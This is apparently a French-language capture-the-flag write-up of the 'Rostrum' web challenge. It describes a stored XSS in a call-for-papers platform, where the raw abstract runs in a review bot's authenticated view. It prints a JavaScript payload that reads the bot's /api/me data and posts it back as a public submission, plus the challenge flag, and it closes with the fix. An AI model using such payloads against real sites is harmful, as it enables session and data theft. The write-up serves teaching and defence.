---
layout: post
title: "Hack The Holidays — Rostrum : XSS stocké en contexte comité"
date: 2026-12-26 18:30:00 +0000
categories: [Writeups, Hack The Holidays CTF 2026]
tags: [ctf, web, xss, stored-xss, peshawar-pentesters]
author: josias
hidden: true
description: "Write-up du challenge Rostrum (Hack The Holidays CTF 2026) : un résumé affiché en HTML brut côté comité ouvre un XSS stocké, exécuté par le bot qui relit les propositions."
---

> Challenge web du [Hack The Holidays CTF 2026]({% post_url 2026-12-26-hack-the-holidays-ctf-2026 %}). La compétition est terminée, le flag est donné en fin d'article.
{: .prompt-info }

## Le contexte

Rostrum est une plateforme d'appel à communications : on propose une conférence, et le **comité** relit chaque proposition. Le résumé (abstract) accepte du « texte riche ».

En comparant l'affichage, un détail ressort : côté **public**, le résumé est nettoyé (les balises dangereuses sont retirées) ; mais le résumé **brut** est stocké tel quel, et la vue de relecture du comité l'affiche **sans filtrage**. Comme le comité est un **bot** qui visite les propositions, c'est un **XSS stocké** qui s'exécutera dans un contexte authentifié.

## L'exploitation

L'idée : soumettre un résumé contenant un payload qui, exécuté par le bot du comité, récupère ses ressources authentifiées et les **ré-exfiltre** dans une nouvelle soumission publique que je peux lire ensuite.

```js
// Exécuté dans le navigateur du comité au moment de la relecture
fetch('/api/me')
  .then(r => r.text())
  .then(d => fetch('/submit', {            // renvoi vers une soumission publique
    method: 'POST',
    headers: { 'Content-Type': 'application/json' },
    body: JSON.stringify({ speaker: 'x', title: 'EXFIL', abstract: btoa(d) })
  }));
```

Après le passage du bot, je relis ma soumission « EXFIL » et je décode le contenu.

> **Piège :** `/api/me` renvoie un jeton au format `WEBVERSE{…}`. Il ressemble à un flag mais n'en est pas un — un leurre. Le vrai drapeau se trouve ailleurs dans les données du comité.
{: .prompt-warning }

## À retenir

- Un même champ **nettoyé côté public mais brut côté admin/bot** = XSS stocké en contexte privilégié.
- Dans un CTF, un `WEBVERSE{…}` trouvé trop facilement peut être un leurre : il faut vérifier.
- Le correctif : nettoyer le HTML **à l'affichage dans toutes les vues**, comité compris, pas seulement côté public.

## Flag

Le vrai flag (et non le leurre `/api/me`) :

```
WEBVERSE{3fca5c4f7edf1ed709315052d74b7c93}
```
